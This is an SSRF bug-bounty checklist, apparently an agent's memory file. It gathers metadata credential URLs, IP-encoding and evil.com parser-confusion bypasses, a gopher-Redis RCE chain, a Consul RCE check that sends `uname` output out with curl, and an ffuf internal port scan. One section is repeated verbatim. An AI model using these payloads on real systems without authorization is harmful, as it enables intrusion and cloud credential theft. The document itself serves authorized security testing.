# Server-Side Request Forgery (SSRF) — per-class checklist

> Companion to `skills/ssrf.md` and the registry. Filled from confirmed findings
> and FPs; keep it current.

## Checklist

1. Find server-side fetch surfaces: URL inputs, webhooks, image proxies,
   PDF generators, SSO/redirect handlers, feed importers.
2. Test with a canary domain first (DNS/HTTP log) — non-destructive.
3. Confirm internal reachability: 169.254.169.254 (cloud metadata) only as a
   demonstration, minimal and scoped.
4. Check redirect-follow behavior (SSRF via open redirect chains).
5. Check protocol schemes: file://, gopher://, dict:// (as applicable).

## Confirmed payloads / observations

_(none yet)_

## False-positive patterns

_(none yet — see memory/FALSE_POSITIVE_DB.md)_

## Evidence requirements

- Request showing the URL parameter + response differing between canary and
  internal address (or canary hit log).
- Never capture metadata secrets into evidence; note the exposure only.

## Checklist additions from writeups corpus — 2026-11-05

> Distilled from writeups corpus — 2026-11-05 (source: devanshbatham/Awesome-Bugbounty-Writeups, 166 hydrated)

Append to memory/targets/ssrf.md under `Confirmed payloads / observations`: (a) `http://0.0.0.0:<port>` bypass worked on DownNotifier -- add to first-round probe set. (b) `url=` param on integration/list endpoints leaks third-party OAuth tokens via `Authorization: Bearer` on outbound request (Google Stackdriver). Always replay once `Referer`/custom-header free to confirm cross-user exploitability. (c) DNS-rebinding workflow: TTL=0, dnsFookup/rebinder.html, ~100 Intruder requests, sort by response length -- outliers = rebind landed. (d) `%5C` in path params escapes upstream `/api/` prefix (Airbnb/LivePerson). (e) Verbose errors that echo upstream URL (`null for uri: /api/account/.../chat.asdf`) are oracles for crafting bypass payloads. (f) Allow-listed-only fetcher that accepts vendor-domain but rejects external is a strong SSRF tell -- confirm via cloud-logged bait, record egress subnet. (g) FTP SSRF error `Bad FTP RESPONSE: SSH-2.0-OpenSSH_<ver>` = port scan banner-leak primitive. (h) Internal post-SSRF catalog to probe: Borglet/kubelet/Consul/Monit admin pages, `/getstatus`, `/getFile?FileName=...`. Add under `False-positive patterns`: (i) `0.0.0.0` reflecting in a client-side form before any server fetch is not SSRF -- require Collaborator hit or server-side body change to promote. (j) Rebinder tool hitting *your* public IP and reflecting benign public-IP response is noise; only length/content anomaly vs public baseline confirms rebind.

## Checklist additions from writeups corpus -- 2026-11-05

> Distilled from writeups corpus -- 2026-11-05 (source: devanshbatham/Awesome-Bugbounty-Writeups, 166 hydrated)

Append to memory/targets/ssrf.md under `Confirmed payloads / observations`: (a) `http://0.0.0.0:<port>` bypass worked on DownNotifier -- add to first-round probe set. (b) `url=` param on integration/list endpoints leaks third-party OAuth tokens via `Authorization: Bearer` on outbound request (Google Stackdriver). Always replay once `Referer`/custom-header free to confirm cross-user exploitability. (c) DNS-rebinding workflow: TTL=0, dnsFookup/rebinder.html, ~100 Intruder requests, sort by response length -- outliers = rebind landed. (d) `%5C` in path params escapes upstream `/api/` prefix (Airbnb/LivePerson). (e) Verbose errors that echo upstream URL (`null for uri: /api/account/.../chat.asdf`) are oracles for crafting bypass payloads. (f) Allow-listed-only fetcher that accepts vendor-domain but rejects external is a strong SSRF tell -- confirm via cloud-logged bait, record egress subnet. (g) FTP SSRF error `Bad FTP RESPONSE: SSH-2.0-OpenSSH_<ver>` = port scan banner-leak primitive. (h) Internal post-SSRF catalog to probe: Borglet/kubelet/Consul/Monit admin pages, `/getstatus`, `/getFile?FileName=...`. Add under `False-positive patterns`: (i) `0.0.0.0` reflecting in a client-side form before any server fetch is not SSRF -- require Collaborator hit or server-side body change to promote. (j) Rebinder tool hitting *your* public IP and reflecting benign public-IP response is noise; only length/content anomaly vs public baseline confirms rebind.

## Additions distilled from skills2 + writeups corpus -- 2026-11-09

> Source: `skills2/hunt-ssrf/SKILL.md` (34 disclosed reports) + writeups/index.md grep.

### OOB-or-it-didn't-happen gate (promote this to a hard rule, not a suggestion)
- A server **echoing your URL back in an error message** is NOT confirmation (e.g. SharePoint `/_layouts/15/download.aspx?SourceUrl=` returning `"The Web application at <attacker-URL> could not be found"` — that's client-side error-string formatting inside the app, not a network fetch). Same for a different status code for external vs. `localhost` (can come from a URL-scheme validator, not an actual fetch), and for a delayed response (can be DNS-resolution-attempt delay, not a completed fetch).
- Real confirmation = a DNS lookup or HTTP hit on your unique Collaborator/interactsh subdomain, with the server's source IP/UA.
- **Attribute the callback to ONE parameter before reporting.** Batch-firing one Collaborator payload across several candidate fields (`url`, `apiUrl`, `endpoint`, `target`) in one request makes attribution impossible if a callback fires. Generate a **fresh payload per field**, fire one request per payload, poll between each. Run the negative control (fields that produce *no* callback) and put it in the report — it's what lets the client patch the right field instead of blanket-allowlisting.
- **Blind vs full-read is a different finding, not a nuance.** After a callback confirms egress, check whether the upstream body comes back to you (`-d '{"url":"https://example.com/"}'` → body contains `<title>Example Domain</title>` = full-read, materially higher severity than blind). Also body-diff a known-internal target against a known-external one — a distinct status code on a link-local address (401 from `169.254.169.254` where everything else returns 200) proves reach to a non-routable address even with zero content returned.

### New bypass techniques to add to the probe set
- IPv6/decimal/octal/hex IP-format bypasses when `127.0.0.1`/`169.254.x.x` literal strings are blocklisted: `http://[::ffff:127.0.0.1]/`, `http://2130706433/` (decimal), `http://0x7f000001/` (hex), `http://0177.0.0.1/` (octal), `http://127.1/`, `http://0/`.
- URL-parser confusion: `http://evil.com@127.0.0.1/`, `http://127.0.0.1#evil.com`, `http://evil.com\.127.0.0.1/` (backslash).
- **App-layer input-encoding bypass**: when the target URL is wrapped (base64 in a path segment, double-URL-encoded, JSON-nested), the front-end filter inspects the *raw* input while the backend decodes it before fetching. `GET /proxy/aHR0cDovLzE2OS4yNTQuMTY5LjI1NC8=/x.js` = base64 for `http://169.254.169.254/` (disclosed: reports/1189367). Always test whether the param is decoded once, twice, or base64'd before the fetch.
- **Path-normalization / semicolon bypass**: when an edge/front-end filter blocks `url=` to internal hosts but the *origin* re-normalizes path segments the edge left intact, `GET /;/;/resource/md/get/url?url=http://oast.example/` can route around the edge filter entirely (disclosed: reports/2035332).
- Cloud metadata full endpoint set to always include: GCP `http://metadata.google.internal/computeMetadata/v1/` (needs `Metadata-Flavor: Google` — test if the server adds it automatically), AWS IMDSv1 `http://169.254.169.254/latest/meta-data/iam/security-credentials/`, AWS ECS task creds `http://169.254.170.2${AWS_CONTAINER_CREDENTIALS_RELATIVE_URI}`, Azure `http://169.254.169.254/metadata/instance?api-version=2021-02-01` (needs `Metadata: true` header), Kubernetes SA token via `file:///var/run/secrets/kubernetes.io/serviceaccount/token`.
- Internal post-SSRF port catalog (non-top-1000, full TCP scan once egress confirmed): kubelet 10250/10255, etcd 2379, Consul 8500, Redis 6379 (gopher), Elasticsearch 9200, Kibana 5601, Prometheus 9090.
- `gopher://` to internal Redis is still a live RCE chain: Yahoo Mail blind SSRF → gopher → `CONFIG SET dir` + `SET`/`BGSAVE` wrote a cron job → RCE, $15,000 (2020).

### Real-impact anchor cases (cite exact report ID, don't paraphrase from memory)
- HackerOne Analytics PDF generator SSRF → AWS IMDSv1 via injected `<iframe>` in server-rendered template, $25,000, H1 #2262382 (2023).
- Shopify Exchange screenshot service → GCP metadata → container root, H1 #341876 (2018), $25,000 — canonical headless-browser-to-metadata chain.
- Concrete CMS DNS-rebinding bypass of SSRF mitigation → AWS IAM keys, H1 #1369312 (2021) — needed 2-3 requests to win the validate/fetch DNS race.
- Reddit Matrix blind SSRF in `preview_url` API, H1 #1960765 (2023), $6,000 — internal port/IP enumerated purely via response-code/timing differences, no body ever returned.
- Azure DevOps Service Hooks SSRF + DNS rebinding in `endpointproxy`, chained CRLF injection to set the `Metadata: true` header Azure IMDS requires (2023-2024, $15,000 total across 3 reports).

### False-positive additions
- A delayed response alone is not evidence of an outbound fetch — DNS resolution inside a URL *validator* (that never fetches) can also be slow.
- Different error bodies for internal vs external hostnames can come from a pre-fetch allowlist/validator layer, not from the fetch itself — only a callback or a body-diff on *content* (not just shape) proves the request left the server.

## Checklist additions distilled from writeups corpus -- 2026-11-05 -- ngalongc-bug-bounty-reference

> Distilled from writeups corpus -- 2026-11-05 (source: ngalongc-bug-bounty-reference)

Add to memory/targets/ssrf.md: (1) Fingerprint pattern — verbose error bodies that echo the upstream URL template (e.g. `null for uri: /api/account/.../chat.asdf`) tell you the exact server-side URL structure; probe adjacent paths and traversal with `%5C`. (2) Target class 'routing-based SSRF' owns proxy IPs — document every reverse-proxy/load-balancer frontend in MINDMAP with its own vhost allowlist tests, don't just test the app host. (3) Pattern: when the body is never returned, map errors as an oracle before giving up (HTTP 4xx leaks body, 200-invalid-XML fingerprints service, connection-reset = non-HTTP protocol, timeout = filtered). Include the Consul/NRPE/SSH reference table. (4) Pattern: UGC link previews (tweets, Slack unfurl, issue/PR bodies, chat) + import connectors + diagnostic tools (Dig/Ping/Trace apps) + SOAP/WSDL/OIDC `.well-known` fetchers are the four richest SSRF funnels — enumerate all four before pivoting classes. (5) OpSec reminder: when registering a Consul `script` check for RCE proof, use `uname -a | curl -d @-` (data-only exfil), interval ≥60s, and DELETE the check post-report — don't leave a backdoor. (6) Delay memory: some SSRF pingbacks arrive hours or 24h later (analytics, UAProf, cached refetches) — never discard a target because the Collaborator is silent at t+0; keep a 48h watch window.

## Checklist additions distilled from writeups corpus -- 2026-11-05 -- devanshbatham-awesome-bugbounty-writeups

> Distilled from writeups corpus -- 2026-11-05 (source: devanshbatham-awesome-bugbounty-writeups)

Append to memory/targets/ssrf.md under `Confirmed payloads / observations`: (a) `http://0.0.0.0:<port>` bypass worked on DownNotifier -- add to first-round probe set. (b) `url=` param on integration/list endpoints leaks third-party OAuth tokens via `Authorization: Bearer` on outbound request (Google Stackdriver). Always replay once `Referer`/custom-header free to confirm cross-user exploitability. (c) DNS-rebinding workflow: TTL=0, dnsFookup/rebinder.html, ~100 Intruder requests, sort by response length -- outliers = rebind landed. (d) `%5C` in path params escapes upstream `/api/` prefix (Airbnb/LivePerson). (e) Verbose errors that echo upstream URL (`null for uri: /api/account/.../chat.asdf`) are oracles for crafting bypass payloads. (f) Allow-listed-only fetcher that accepts vendor-domain but rejects external is a strong SSRF tell -- confirm via cloud-logged bait, record egress subnet. (g) FTP SSRF error `Bad FTP RESPONSE: SSH-2.0-OpenSSH_<ver>` = port scan banner-leak primitive. (h) Internal post-SSRF catalog to probe: Borglet/kubelet/Consul/Monit admin pages, `/getstatus`, `/getFile?FileName=...`. Add under `False-positive patterns`: (i) `0.0.0.0` reflecting in a client-side form before any server fetch is not SSRF -- require Collaborator hit or server-side body change to promote. (j) Rebinder tool hitting *your* public IP and reflecting benign public-IP response is noise; only length/content anomaly vs public baseline confirms rebind.

## Trending technique additions -- 2026-11-09 -- web research

> New URL-parser-differential bypasses disclosed in 2026, beyond the IPv6/decimal/hex/octal/userinfo
> set already documented above. Root cause is the same class (allowlist validator and the actual
> HTTP client/fetch layer parse the URL differently) but these are new concrete shapes to add to the
> probe set.

- **Trailing-dot host bypass**: `http://127.0.0.1./` — WHATWG/Chromium URL parsers silently drop the
  empty final label after a trailing dot and still resolve it to the loopback address, while a naive
  string-match validator checking for the literal `127.0.0.1` (no trailing dot) lets it through.
  Always test every blocklisted host with a trailing `.` appended.
- **Double-port / malformed-authority confusion** (CVE-2026-50168, Angular SSR `@angular/platform-server`,
  reopened an earlier fix CVE-2026-46417): `http://evil.com:80:80/path` — a strict parser used for the
  allowlist check rejects the malformed authority and treats the host as "not on the allowlist" (fails
  closed in the validator's logic, but the validator's *rejection* was being used to mean "skip the
  check" rather than "block"), while a lenient downstream parser (e.g. Domino DOM parser) accepts the
  same string and uses it as the fetch origin. Generalizes: whenever a target has two separate URL-parsing
  stages (validate vs. fetch), feed each stage a malformed-but-differently-tolerated variant and diff.
- **Backslash-before-`@` userinfo confusion** (distinct from the already-documented `evil.com\.127.0.0.1`
  backslash-as-dot trick): `http://target.com\@evil.com/` or `http://target.com/\@evil.com` — seen live
  in a pre-0.17.0 vLLM advisory and a V-language `net.urllib` vs `net.http` advisory (CVE-2026-67201):
  the validator's parser treats the backslash as part of the host/path and extracts `target.com` as the
  trusted host, while the actual HTTP client normalizes the backslash to a forward slash or folds it into
  the authority section and connects to `evil.com` instead. Test both directions (backslash before and
  after the `@`) since different libraries normalize differently.
- **Zero-padded / non-canonical numeric IPv4 octets** (extends the existing decimal/hex/octal set):
  `http://0127.0.0.1/`, `http://127.000.000.1/` — some parsers treat a leading-zero octet as octal (as
  already noted for `0177.0.0.1`) while others just strip the padding and resolve it as decimal; try
  leading-zero variants on EVERY octet position, not just the first, since validators that only special-case
  octet 1 miss `127.0.0.01`-style padding on the trailing octets.

Sources: [CVE-2026-50168: Angular SSR SSRF Allowlist Bypass](https://www.herodevs.com/blog-posts/cve-2026-50168-angular-ssr-ssrf-allowlist-bypass-via-url-parser-differential-in-angular-platform-server), [V 0.5.2 SSRF Bypass via Parser Differential](https://www.vulncheck.com/advisories/v-ssrf-bypass-via-parser-differential-in-net-urllib-and-net-http), [SSRF Backslash-At URL Authority Confusion](https://www.netzilo.com/threats/ssrf-backslash-at-url-bypass), [ATR-2026-02864: Non-Canonical Numeric IPv4 Host](https://agentthreatrule.org/en/rules/ATR-2026-02864) — all accessed 2026-11-09. Treat CVE numbers/CVSS as needing primary-source (NVD/vendor advisory) confirmation before citing in a report.

## Discovery methodology distilled from writeups corpus -- 2026-11-10

> Source: infosecwriteups.com "SSRF To Internal Data Access Via PDF Print Feature"
> (reconstructed via proxy — treat exact payloads as approximate).

- **High-value surface pattern:** any feature that converts client content into a
  server-rendered document (HTML→PDF "print" buttons, HTML→image export, template
  renderers, report generators) is a strong SSRF/LFI candidate by default — the
  rendering engine fetches resources referenced inside the HTML it's given
  (`<img>`, `<iframe>`, external stylesheets) from the *server* side, with different
  network/filesystem privileges than the user's browser.
- **Don't trust "looks encrypted."** The author almost skipped testing a request body
  because it "looked encrypted" — it was just Base64. Always decode-and-inspect before
  ruling a parameter out of scope for a given test class.
- **Encode → inject → re-encode → replay loop:** when the vulnerable field is wrapped in
  an encoding layer (Base64 HTML blob here), build that loop into your workflow rather
  than testing payloads raw against the wrapped value.
- **Treat payload-family failure as a fingerprinting signal, not a dead end.** Linux-path
  SSRF/LFI payloads produced nothing; subtle response/error signals revealed the backend
  renderer was Windows, which was the actual unlock — switch payload families (Windows
  local paths) instead of iterating harder on the wrong OS assumption.
- **Confirmation bar:** a request not erroring is not enough — push until attacker-chosen
  content is reflected back from the server side (file contents embedded in the rendered
  output here) before calling it confirmed.

## Additions from 2026 research (PortSwigger + ProjectDiscovery + Intigriti, 2026-11-23)

- [ ] **SSRF via OpenID discovery:** Gitea and similar platforms with OpenID Connect support —
  the discovery endpoint fetches the provider's `.well-known/openid-configuration` server-side.
  Supply an attacker-controlled OpenID provider URL. (CVE-2026-25946, Gitea)
- [ ] **Full-read SSRF in note-taking apps:** SiYuan and similar self-hosted note apps that
  fetch/embed remote resources. (CVE-2026-32110)
- [ ] **SSRF via protocol-relative URLs:** `//attacker.com/path` bypasses scheme checks in some
  URL parsers (CVE-2026-25765, Faraday Ruby gem)
- [ ] **SSRF port scan via ffuf:** Use ffuf to fuzz the port number in an SSRF payload:
  `ffuf -u "http://target/fetch?url=http://127.0.0.1:FUZZ/" -w ports.txt` to discover
  internal services and escalate severity from medium to high/critical
- [ ] **Auth bypass → SSRF chain:** Budibase pattern — auth bypass via query-string regex →
  SSRF in `/api/queries/import/info` → reach internal CouchDB at `couchdb-service:5984` →
  map entire Docker network. Always chain SSRF with auth bypass for maximum impact.
  (CVE-2026-31816, CVSS 9.1)
